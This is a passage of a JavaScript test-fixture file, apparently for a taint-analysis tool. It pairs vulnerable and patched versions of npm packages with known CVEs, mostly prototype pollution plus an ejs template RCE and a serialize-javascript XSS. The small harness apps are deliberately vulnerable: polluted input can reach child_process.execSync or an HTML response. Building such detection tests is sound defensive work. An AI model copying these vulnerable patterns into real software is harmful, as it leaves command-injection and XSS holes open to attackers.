      return hit ? null : 'expected command sink flow via minimist 1.2.5 prototype pollution (CVE-2021-44906)';
    },
  },
  {
    id: 'cve-node-minimist-1.2.6-patch',
    mode: 'node-cjs',
    pkgName: 'minimist',
    bundle: 'cve-ab/minimist-1.2.6.js',
    appJs: 'const minimist = require("minimist"); const cp = require("node:child_process"); minimist(process.argv.slice(2)); const probe = {}; if (probe.a && probe.a.b) cp.execSync(probe.a.b);',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 30000 },
    verify: (trace) => {
      const hit = trace.calls.some(c => c.site && c.site.file === 'app.js' && c.callee && c.callee.calleeName === 'minimist');
      const guarded = trace.calls.some(c =>
        c.site && c.site.file === 'node_modules/minimist/index.js' &&
        c.callee && c.callee.calleeName === 'isConstructorOrProto'
      );
      return (hit && guarded) ? null : 'app.js did not invoke minimist with isConstructorOrProto guard (vacuous)';
    },
  },
  // 22. Node CJS extend 3.0.1 vs 3.0.2 — CVE-2018-16491 (prototype pollution via deep extend)
  {
    id: 'cve-node-extend-3.0.1-vuln',
    mode: 'node-cjs',
    pkgName: 'extend',
    bundle: 'cve-ab/extend-3.0.1.js',
    appJs: 'const extend = require("extend"); const cp = require("node:child_process"); extend(true, {}, JSON.parse(process.argv[2])); const probe = {}; if (probe.cmd) cp.execSync(probe.cmd);',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 25000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'command' && f.sink.location && f.sink.location.file === 'app.js'
      );
      return hit ? null : 'expected command sink flow via extend 3.0.1 prototype pollution (CVE-2018-16491)';
    },
  },
  {
    id: 'cve-node-extend-3.0.2-patch',
    mode: 'node-cjs',
    pkgName: 'extend',
    bundle: 'cve-ab/extend-3.0.2.js',
    appJs: 'const extend = require("extend"); const cp = require("node:child_process"); extend(true, {}, JSON.parse(process.argv[2])); const probe = {}; if (probe.cmd) cp.execSync(probe.cmd);',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.calls.some(c => c.site && c.site.file === 'app.js' && c.callee && c.callee.calleeName === 'extend');
      const guarded = trace.calls.some(c =>
        c.site && c.site.file === 'node_modules/extend/index.js' &&
        c.callee && c.callee.calleeName === 'setProperty'
      );
      return (hit && guarded) ? null : 'app.js did not invoke extend 3.0.2 setProperty guard (vacuous)';
    },
  },
  // 23. Node CJS deep-extend 0.5.0 vs 0.5.1 — CVE-2018-3750 (prototype pollution)
  {
    id: 'cve-node-deep-extend-0.5.0-vuln',
    mode: 'node-cjs',
    pkgName: 'deep-extend',
    bundle: 'cve-ab/deep-extend-0.5.0.js',
    appJs: 'const deepExtend = require("deep-extend"); const cp = require("node:child_process"); deepExtend({}, JSON.parse(process.argv[2])); const probe = {}; if (probe.cmd) cp.execSync(probe.cmd);',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'command' && f.sink.location && f.sink.location.file === 'app.js'
      );
      return hit ? null : 'expected command sink flow via deep-extend 0.5.0 prototype pollution (CVE-2018-3750)';
    },
  },
  {
    id: 'cve-node-deep-extend-0.5.1-patch',
    mode: 'node-cjs',
    pkgName: 'deep-extend',
    bundle: 'cve-ab/deep-extend-0.5.1.js',
    appJs: 'const deepExtend = require("deep-extend"); const cp = require("node:child_process"); deepExtend({}, JSON.parse(process.argv[2])); const probe = {}; if (probe.cmd) cp.execSync(probe.cmd);',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.calls.some(c => c.site && c.site.file === 'app.js' && c.callee && c.callee.calleeName === 'deepExtend');
      return hit ? null : 'app.js did not invoke deep-extend 0.5.1 (vacuous)';
    },
  },
  // 24. Node CJS mixin-deep 1.3.1 vs 1.3.2 — CVE-2019-10746 (prototype pollution via constructor.prototype)
  {
    id: 'cve-node-mixin-deep-1.3.1-vuln',
    mode: 'node-cjs',
    pkgName: 'mixin-deep',
    bundle: 'cve-ab/mixin-deep-1.3.1.js',
    deps: {
      'is-extendable': 'cve-ab/is-extendable-0.1.1.js',
      'for-in': 'cve-ab/for-in-1.0.2.js',
    },
    appJs: 'const mixinDeep = require("mixin-deep"); const cp = require("node:child_process"); mixinDeep({}, JSON.parse(process.argv[2])); const probe = {}; if (probe.cmd) cp.execSync(probe.cmd);',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'command' && f.sink.location && f.sink.location.file === 'app.js'
      );
      return hit ? null : 'expected command sink flow via mixin-deep 1.3.1 prototype pollution (CVE-2019-10746)';
    },
  },
  {
    id: 'cve-node-mixin-deep-1.3.2-patch',
    mode: 'node-cjs',
    pkgName: 'mixin-deep',
    bundle: 'cve-ab/mixin-deep-1.3.2.js',
    deps: {
      'is-extendable': 'cve-ab/is-extendable-0.1.1.js',
      'for-in': 'cve-ab/for-in-1.0.2.js',
    },
    appJs: 'const mixinDeep = require("mixin-deep"); const cp = require("node:child_process"); mixinDeep({}, JSON.parse(process.argv[2])); const probe = {}; if (probe.cmd) cp.execSync(probe.cmd);',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.calls.some(c => c.site && c.site.file === 'app.js' && c.callee && c.callee.calleeName === 'mixinDeep');
      const guarded = trace.calls.some(c =>
        c.site && c.site.file === 'node_modules/mixin-deep/index.js' &&
        c.callee && c.callee.calleeName === 'isValidKey'
      );
      return (hit && guarded) ? null : 'app.js did not invoke mixin-deep 1.3.2 with isValidKey guard (vacuous)';
    },
  },
  // 25. Node CJS ejs 3.1.6 vs 3.1.7 — CVE-2022-29078 (template RCE via outputFunctionName)
  {
    id: 'cve-node-ejs-3.1.6-vuln',
    mode: 'node-cjs',
    pkgName: 'ejs',
    pkgJson: { name: 'ejs', version: '3.1.6', main: './lib/ejs.js' },
    pkgFiles: {
      'lib/ejs.js': 'cve-ab/ejs-3.1.6.js',
      'lib/utils.js': 'cve-ab/ejs-utils-3.1.6.js',
    },
    appJs: 'const ejs = require("ejs"); ejs.render("<p><%= name %></p>", { name: "world" }, { outputFunctionName: process.argv[2] });',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 20000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'code' && f.sink.location && f.sink.location.file === 'node_modules/ejs/lib/ejs.js'
      );
      return hit ? null : 'expected code sink flow via ejs 3.1.6 outputFunctionName (CVE-2022-29078)';
    },
  },
  {
    id: 'cve-node-ejs-3.1.7-patch',
    mode: 'node-cjs',
    pkgName: 'ejs',
    pkgJson: { name: 'ejs', version: '3.1.7', main: './lib/ejs.js' },
    pkgFiles: {
      'lib/ejs.js': 'cve-ab/ejs-3.1.7.js',
      'lib/utils.js': 'cve-ab/ejs-utils-3.1.7.js',
    },
    appJs: 'const ejs = require("ejs"); ejs.render("<p><%= name %></p>", { name: "world" }, { outputFunctionName: process.argv[2] });',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 20000 },
    verify: (trace) => {
      const hit = trace.calls.some(c => c.site && c.site.file === 'app.js' && c.callee && c.callee.methodName === 'render');
      const compiled = trace.calls.some(c =>
        c.site && c.site.file === 'node_modules/ejs/lib/ejs.js' &&
        c.resolved && c.resolved.effect && c.resolved.effect.kind === 'code-eval' &&
        c.resolved.effect.form === 'function-ctor'
      );
      return (hit && compiled) ? null : 'app.js did not invoke ejs 3.1.7 compile path (vacuous)';
    },
  },
  // 26. Node CJS merge 1.2.0 vs 1.2.1 — CVE-2018-16469 (prototype pollution via merge.recursive)
  {
    id: 'cve-node-merge-1.2.0-vuln',
    mode: 'node-cjs',
    pkgName: 'merge',
    bundle: 'cve-ab/merge-1.2.0.js',
    appJs: 'const merge = require("merge"); const cp = require("node:child_process"); merge.recursive({}, JSON.parse(process.argv[2])); const probe = {}; if (probe.cmd) cp.execSync(probe.cmd);',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'command' && f.sink.location && f.sink.location.file === 'app.js'
      );
      return hit ? null : 'expected command sink flow via merge 1.2.0 prototype pollution (CVE-2018-16469)';
    },
  },
  {
    id: 'cve-node-merge-1.2.1-patch',
    mode: 'node-cjs',
    pkgName: 'merge',
    bundle: 'cve-ab/merge-1.2.1.js',
    appJs: 'const merge = require("merge"); const cp = require("node:child_process"); merge.recursive({}, JSON.parse(process.argv[2])); const probe = {}; if (probe.cmd) cp.execSync(probe.cmd);',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.calls.some(c => c.site && c.site.file === 'app.js' && c.callee && c.callee.methodName === 'recursive');
      return hit ? null : 'app.js did not invoke merge.recursive (vacuous)';
    },
  },
  // 27. Node CJS flat 5.0.0 vs 5.0.1 — CVE-2020-36632 (prototype pollution via flat.unflatten)
  {
    id: 'cve-node-flat-5.0.0-vuln',
    mode: 'node-cjs',
    pkgName: 'flat',
    bundle: 'cve-ab/flat-5.0.0.js',
    deps: { 'is-buffer': 'cve-ab/is-buffer-2.0.5.js' },
    appJs: 'const flat = require("flat"); const cp = require("node:child_process"); flat.unflatten(JSON.parse(process.argv[2])); const probe = {}; if (probe.cmd) cp.execSync(probe.cmd);',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 20000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'command' && f.sink.location && f.sink.location.file === 'app.js'
      );
      return hit ? null : 'expected command sink flow via flat 5.0.0 prototype pollution (CVE-2020-36632)';
    },
  },
  {
    id: 'cve-node-flat-5.0.1-patch',
    mode: 'node-cjs',
    pkgName: 'flat',
    bundle: 'cve-ab/flat-5.0.1.js',
    deps: { 'is-buffer': 'cve-ab/is-buffer-2.0.5.js' },
    appJs: 'const flat = require("flat"); const cp = require("node:child_process"); flat.unflatten(JSON.parse(process.argv[2])); const probe = {}; if (probe.cmd) cp.execSync(probe.cmd);',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 20000 },
    verify: (trace) => {
      const hit = trace.calls.some(c => c.site && c.site.file === 'app.js' && c.callee && c.callee.methodName === 'unflatten');
      return hit ? null : 'app.js did not invoke flat.unflatten (vacuous)';
    },
  },
  // 28. Node CJS dot-object 2.1.2 vs 2.1.3 — CVE-2020-28278 (prototype pollution via dot.str)
  {
    id: 'cve-node-dot-object-2.1.2-vuln',
    mode: 'node-cjs',
    pkgName: 'dot-object',
    bundle: 'cve-ab/dot-object-2.1.2.js',
    appJs: 'const dot = require("dot-object"); const cp = require("node:child_process"); dot.str(process.argv[2], process.argv[3], {}); const probe = {}; if (probe.cmd) cp.execSync(probe.cmd);',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'command' && f.sink.location && f.sink.location.file === 'app.js'
      );
      return hit ? null : 'expected command sink flow via dot-object 2.1.2 prototype pollution (CVE-2020-28278)';
    },
  },
  {
    id: 'cve-node-dot-object-2.1.3-patch',
    mode: 'node-cjs',
    pkgName: 'dot-object',
    bundle: 'cve-ab/dot-object-2.1.3.js',
    appJs: 'const dot = require("dot-object"); const cp = require("node:child_process"); dot.str(process.argv[2], process.argv[3], {}); const probe = {}; if (probe.cmd) cp.execSync(probe.cmd);',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.calls.some(c => c.site && c.site.file === 'app.js' && c.callee && c.callee.methodName === 'str');
      return hit ? null : 'app.js did not invoke dot.str (vacuous)';
    },
  },
  // 29. Node CJS hoek 4.2.0 vs 4.2.1 — CVE-2018-3728 (prototype pollution via Hoek.merge)
  {
    id: 'cve-node-hoek-4.2.0-vuln',
    mode: 'node-cjs',
    pkgName: 'hoek',
    pkgJson: { name: 'hoek', version: '4.2.0', main: './lib/index.js' },
    pkgFiles: {
      'lib/index.js': 'cve-ab/hoek-4.2.0.js',
      'lib/escape.js': 'cve-ab/hoek-escape-4.2.0.js',
    },
    appJs: 'const Hoek = require("hoek"); const cp = require("node:child_process"); Hoek.merge({}, JSON.parse(process.argv[2])); const probe = {}; if (probe.cmd) cp.execSync(probe.cmd);',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'command' && f.sink.location && f.sink.location.file === 'app.js'
      );
      return hit ? null : 'expected command sink flow via hoek 4.2.0 prototype pollution (CVE-2018-3728)';
    },
  },
  {
    id: 'cve-node-hoek-4.2.1-patch',
    mode: 'node-cjs',
    pkgName: 'hoek',
    pkgJson: { name: 'hoek', version: '4.2.1', main: './lib/index.js' },
    pkgFiles: {
      'lib/index.js': 'cve-ab/hoek-4.2.1.js',
      'lib/escape.js': 'cve-ab/hoek-escape-4.2.1.js',
    },
    appJs: 'const Hoek = require("hoek"); const cp = require("node:child_process"); Hoek.merge({}, JSON.parse(process.argv[2])); const probe = {}; if (probe.cmd) cp.execSync(probe.cmd);',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.calls.some(c => c.site && c.site.file === 'app.js' && c.callee && c.callee.methodName === 'merge');
      return hit ? null : 'app.js did not invoke Hoek.merge (vacuous)';
    },
  },
  // 30. Node CJS serialize-javascript 2.1.0 vs 2.1.1 — CVE-2019-16769 (XSS via unescaped RegExp serialization)
  {
    id: 'cve-node-serialize-javascript-2.1.0-vuln',
    mode: 'node-cjs',
    pkgName: 'serialize-javascript',
    bundle: 'cve-ab/serialize-javascript-2.1.0.js',
    deps: { 'randombytes': 'cve-ab/randombytes-2.1.0.js' },
    appJs: 'const http = require("node:http"); const serialize = require("serialize-javascript"); http.createServer((req, res) => { res.setHeader("Content-Type", "text/html"); res.end("<textarea>" + serialize({ re: new RegExp(req.url) }) + "</textarea>"); });',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'html' && f.sink.location && f.sink.location.file === 'app.js'
      );
      return hit ? null : 'expected html sink flow via serialize-javascript 2.1.0 RegExp XSS (CVE-2019-16769)';
    },
  },
  {
    id: 'cve-node-serialize-javascript-2.1.1-patch',
    mode: 'node-cjs',
    pkgName: 'serialize-javascript',
    bundle: 'cve-ab/serialize-javascript-2.1.1.js',
    deps: { 'randombytes': 'cve-ab/randombytes-2.1.0.js' },
    appJs: 'const http = require("node:http"); const serialize = require("serialize-javascript"); http.createServer((req, res) => { res.setHeader("Content-Type", "text/html"); res.end("<textarea>" + serialize({ re: new RegExp(req.url) }) + "</textarea>"); });',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const serHit = trace.calls.some(c => c.site && c.site.file === 'app.js' && c.callee && c.callee.calleeName === 'serialize');
      const endCall = trace.calls.find(c => c.site && c.site.file === 'app.js' && c.callee && c.callee.methodName === 'end');
      const arg0 = endCall && endCall.args && endCall.args[0];
      const hasNet = !!(arg0 && arg0.labels && arg0.labels.has('network'));
      const hasEsc = !!(arg0 && arg0.sanitizedFor && arg0.sanitizedFor.has('!<') && arg0.sanitizedFor.has('!/'));
      return (serHit && hasNet && hasEsc) ? null : 'app.js did not reach res.end with escaped network-labeled output (vacuous)';
    },
  },
  // 31. Node CJS object-path 0.11.4 vs 0.11.5 — CVE-2020-15256 (prototype pollution via withInheritedProps string path)
  {
    id: 'cve-node-object-path-0.11.4-str-vuln',
    mode: 'node-cjs',
    pkgName: 'object-path',
    bundle: 'cve-ab/object-path-0.11.4.js',
    appJs: 'const op = require("object-path"); const cp = require("node:child_process"); op.withInheritedProps.set({}, process.argv[2], process.argv[3]); const probe = {}; if (probe.cmd) cp.execSync(probe.cmd);',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'command' && f.sink.location && f.sink.location.file === 'app.js'
      );
      return hit ? null : 'expected command sink flow via object-path 0.11.4 withInheritedProps (CVE-2020-15256)';
    },
  },
  {
    id: 'cve-node-object-path-0.11.5-str-patch',
    mode: 'node-cjs',
    pkgName: 'object-path',
    bundle: 'cve-ab/object-path-0.11.5.js',
    appJs: 'const op = require("object-path"); const cp = require("node:child_process"); op.withInheritedProps.set({}, process.argv[2], process.argv[3]); const probe = {}; if (probe.cmd) cp.execSync(probe.cmd);',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.calls.some(c => c.site && c.site.file === 'app.js' && c.callee && c.callee.methodName === 'set');
      return hit ? null : 'app.js did not invoke object-path 0.11.5 set (vacuous)';
    },
  },
  // 32. Node CJS object-path 0.11.5 vs 0.11.8 — CVE-2021-3805 / CVE-2021-23434 (non-string array path bypass in withInheritedProps)
  {
    id: 'cve-node-object-path-0.11.5-json-vuln',
    mode: 'node-cjs',
    pkgName: 'object-path',
    bundle: 'cve-ab/object-path-0.11.5.js',
    appJs: 'const op = require("object-path"); const cp = require("node:child_process"); op.withInheritedProps.set({}, JSON.parse(process.argv[2]), process.argv[3]); const probe = {}; if (probe.cmd) cp.execSync(probe.cmd);',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'command' && f.sink.location && f.sink.location.file === 'app.js'
      );
      return hit ? null : 'expected command sink flow via object-path 0.11.5 non-string array path bypass (CVE-2021-3805)';
    },
  },
  {
    id: 'cve-node-object-path-0.11.8-json-patch',
    mode: 'node-cjs',
    pkgName: 'object-path',
    bundle: 'cve-ab/object-path-0.11.8.js',
    appJs: 'const op = require("object-path"); const cp = require("node:child_process"); op.withInheritedProps.set({}, JSON.parse(process.argv[2]), process.argv[3]); const probe = {}; if (probe.cmd) cp.execSync(probe.cmd);',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.calls.some(c => c.site && c.site.file === 'app.js' && c.callee && c.callee.methodName === 'set');
      return hit ? null : 'app.js did not invoke object-path 0.11.8 set (vacuous)';
    },
  },
  // 33. Node CJS set-value 2.0.0 vs 2.0.1 — CVE-2019-10747 (2.x branch prototype pollution; patched via Array.filter(isValidKey) + 5 transitive npm deps)
  {
    id: 'cve-node-set-value-2.0.0-vuln',
    mode: 'node-cjs',
    pkgName: 'set-value',
    bundle: 'cve-ab/set-value-2.0.0.js',
    deps: {
      'split-string': 'cve-ab/split-string-3.1.0.js',
      'extend-shallow': 'cve-ab/extend-shallow-2.0.1.js',
      'is-plain-object': 'cve-ab/is-plain-object-2.0.4.js',
      'is-extendable': 'cve-ab/is-extendable-0.1.1.js',
      'isobject': 'cve-ab/isobject-3.0.1.js',
    },
    appJs: 'const set = require("set-value"); const cp = require("node:child_process"); set({}, process.argv[2], process.argv[3]); const probe = {}; if (probe.cmd) cp.execSync(probe.cmd);',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'command' && f.sink.location && f.sink.location.file === 'app.js'
      );
      return hit ? null : 'expected command sink flow via set-value 2.0.0 prototype pollution (CVE-2019-10747)';
    },
  },
  {
    id: 'cve-node-set-value-2.0.1-patch',
    mode: 'node-cjs',
    pkgName: 'set-value',
    bundle: 'cve-ab/set-value-2.0.1.js',
    deps: {
      'split-string': 'cve-ab/split-string-3.1.0.js',
      'extend-shallow': 'cve-ab/extend-shallow-2.0.1.js',
      'is-plain-object': 'cve-ab/is-plain-object-2.0.4.js',
      'is-extendable': 'cve-ab/is-extendable-0.1.1.js',
      'isobject': 'cve-ab/isobject-3.0.1.js',
    },
    appJs: 'const set = require("set-value"); const cp = require("node:child_process"); set({}, process.argv[2], process.argv[3]); const probe = {}; if (probe.cmd) cp.execSync(probe.cmd);',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.calls.some(c => c.site && c.site.file === 'app.js' && c.callee && c.callee.calleeName === 'set');
      const splitHit = trace.calls.some(c => c.site && c.site.file === 'node_modules/split-string/index.js');
      return (hit && splitHit) ? null : 'app.js did not invoke set-value 2.0.1 through split-string (vacuous)';
    },
  },
  // 34. Node CJS dset 2.0.1 vs 3.1.2 — CVE-2020-28277 (prototype pollution via dot-path traversal)
  {
    id: 'cve-node-dset-2.0.1-vuln',
    mode: 'node-cjs',
    pkgName: 'dset',
    bundle: 'cve-ab/dset-2.0.1.js',
    appJs: 'const dset = require("dset"); const cp = require("node:child_process"); dset({}, process.argv[2], process.argv[3]); const probe = {}; if (probe.cmd) cp.execSync(probe.cmd);',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'command' && f.sink.location && f.sink.location.file === 'app.js'
      );
      return hit ? null : 'expected command sink flow via dset 2.0.1 prototype pollution (CVE-2020-28277)';
    },
  },
  {
    id: 'cve-node-dset-3.1.2-patch',
    mode: 'node-cjs',
    pkgName: 'dset',
    bundle: 'cve-ab/dset-3.1.2.js',
    appJs: 'const { dset } = require("dset"); const cp = require("node:child_process"); dset({}, process.argv[2], process.argv[3]); const probe = {}; if (probe.cmd) cp.execSync(probe.cmd);',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.calls.some(c => c.site && c.site.file === 'app.js' && c.callee && c.callee.calleeName === 'dset');
      return hit ? null : 'app.js did not invoke dset 3.1.2 (vacuous)';
    },
  },
  // 35. Node CJS pathval 1.1.0 vs 1.1.1 — CVE-2020-7751 (Chai pathval prototype pollution via setPathValue)
  {
    id: 'cve-node-pathval-1.1.0-vuln',
    mode: 'node-cjs',
    pkgName: 'pathval',
    bundle: 'cve-ab/pathval-1.1.0.js',
    appJs: 'const pathval = require("pathval"); const cp = require("node:child_process"); pathval.setPathValue({}, process.argv[2], process.argv[3]); const probe = {}; if (probe.cmd) cp.execSync(probe.cmd);',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'command' && f.sink.location && f.sink.location.file === 'app.js'
      );
      return hit ? null : 'expected command sink flow via pathval 1.1.0 setPathValue (CVE-2020-7751)';
    },
  },
  {
    id: 'cve-node-pathval-1.1.1-patch',
    mode: 'node-cjs',
    pkgName: 'pathval',
    bundle: 'cve-ab/pathval-1.1.1.js',
    appJs: 'const pathval = require("pathval"); const cp = require("node:child_process"); pathval.setPathValue({}, process.argv[2], process.argv[3]); const probe = {}; if (probe.cmd) cp.execSync(probe.cmd);',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.calls.some(c => c.site && c.site.file === 'app.js' && c.callee && c.callee.methodName === 'setPathValue');
      const parseHit = trace.calls.some(c => c.site && c.site.file === 'node_modules/pathval/index.js' && c.callee && c.callee.calleeName === 'parsePath');
      return (hit && parseHit) ? null : 'app.js did not invoke pathval 1.1.1 setPathValue -> parsePath (vacuous)';
    },
  },
  // 36. Node CJS mpath 0.5.0 vs 0.5.1 — CVE-2018-16490 (Mongoose mpath constructor.prototype bypass when only __proto__ was guarded)
  {
    id: 'cve-node-mpath-0.5.0-vuln',
    mode: 'node-cjs',
    pkgName: 'mpath',
    bundle: 'cve-ab/mpath-0.5.0.js',
    pkgFiles: {
      'lib/index.js': 'cve-ab/mpath-0.5.0-lib.js',
    },
    appJs: 'const mpath = require("mpath"); const cp = require("node:child_process"); mpath.set(process.argv[2], process.argv[3], {}); const probe = {}; if (probe.cmd) cp.execSync(probe.cmd);',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'command' && f.sink.location && f.sink.location.file === 'app.js'
      );
      return hit ? null : 'expected command sink flow via mpath 0.5.0 constructor.prototype bypass (CVE-2018-16490)';
    },
  },
  {
    id: 'cve-node-mpath-0.5.1-patch',
    mode: 'node-cjs',
    pkgName: 'mpath',
    bundle: 'cve-ab/mpath-0.5.1.js',
    pkgFiles: {
      'lib/index.js': 'cve-ab/mpath-0.5.1-lib.js',
    },
    appJs: 'const mpath = require("mpath"); const cp = require("node:child_process"); mpath.set(process.argv[2], process.argv[3], {}); const probe = {}; if (probe.cmd) cp.execSync(probe.cmd);',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.calls.some(c => c.site && c.site.file === 'app.js' && c.callee && c.callee.methodName === 'set');
      const idxHit = trace.calls.some(c => c.site && c.site.file === 'node_modules/mpath/lib/index.js' && c.callee && c.callee.methodName === 'indexOf');
      return (hit && idxHit) ? null : 'app.js did not invoke mpath 0.5.1 set + ignoreProperties.indexOf guard (vacuous)';
    },
  },
  // 37. Node CJS property-expr 2.0.2 vs 2.0.3 — CVE-2020-7706 (Yup property-expr cached setter prototype pollution)
  {
    id: 'cve-node-property-expr-2.0.2-vuln',
    mode: 'node-cjs',
    pkgName: 'property-expr',
    bundle: 'cve-ab/property-expr-2.0.2.js',
    appJs: 'const expr = require("property-expr"); const cp = require("node:child_process"); expr.setter(process.argv[2])({}, process.argv[3]); const probe = {}; if (probe.cmd) cp.execSync(probe.cmd);',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'command' && f.sink.location && f.sink.location.file === 'app.js'
      );
      return hit ? null : 'expected command sink flow via property-expr 2.0.2 setter (CVE-2020-7706)';
    },
  },
  {
    id: 'cve-node-property-expr-2.0.3-patch',
    mode: 'node-cjs',
    pkgName: 'property-expr',
    bundle: 'cve-ab/property-expr-2.0.3.js',
    appJs: 'const expr = require("property-expr"); const cp = require("node:child_process"); expr.setter(process.argv[2])({}, process.argv[3]); const probe = {}; if (probe.cmd) cp.execSync(probe.cmd);',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.calls.some(c => c.site && c.site.file === 'app.js' && c.callee && c.callee.methodName === 'setter');
      const normHit = trace.calls.some(c => c.site && c.site.file === 'node_modules/property-expr/index.js' && c.callee && c.callee.calleeName === 'normalizePath');
      return (hit && normHit) ? null : 'app.js did not invoke property-expr 2.0.3 setter -> normalizePath (vacuous)';
    },
  },
  // 38. Node CJS tough-cookie 4.1.2 vs 4.1.3 — CVE-2023-26136 (MemoryCookieStore this.idx = {} vs Object.create(null))
  {
    id: 'cve-node-tough-cookie-4.1.2-vuln',
    mode: 'node-cjs',
    pkgName: 'tough-cookie',
    bundle: 'cve-ab/tough-cookie-4.1.2-memstore.js',
    pkgFiles: {
      'store.js': 'cve-ab/tough-cookie-4.1.2-store.js',
      'permuteDomain.js': 'cve-ab/tough-cookie-4.1.2-permuteDomain.js',
      'pathMatch.js': 'cve-ab/tough-cookie-4.1.2-pathMatch.js',
      'utilHelper.js': 'cve-ab/tough-cookie-4.1.2-utilHelper.js',
      'pubsuffix-psl.js': 'cve-ab/tough-cookie-4.1.2-pubsuffix-psl.js',
    },
    deps: {
      universalify: 'cve-ab/universalify-0.2.0.js',
      psl: 'cve-ab/psl-1.9.0.min.js',
    },
    appJs: 'const { MemoryCookieStore } = require("tough-cookie"); const cp = require("node:child_process"); const store = new MemoryCookieStore(); store.putCookie({ domain: process.argv[2], path: process.argv[3], key: process.argv[4], value: process.argv[5] }, () => {}); const probe = {}; if (probe["/polluted"] && probe["/polluted"].cmd) cp.execSync(probe["/polluted"].cmd.value);',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 25000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'command' && f.sink.location && f.sink.location.file === 'app.js'
      );
      return hit ? null : 'expected command sink flow via tough-cookie 4.1.2 MemoryCookieStore (CVE-2023-26136)';
    },
  },
  {
    id: 'cve-node-tough-cookie-4.1.3-patch',
    mode: 'node-cjs',
    pkgName: 'tough-cookie',
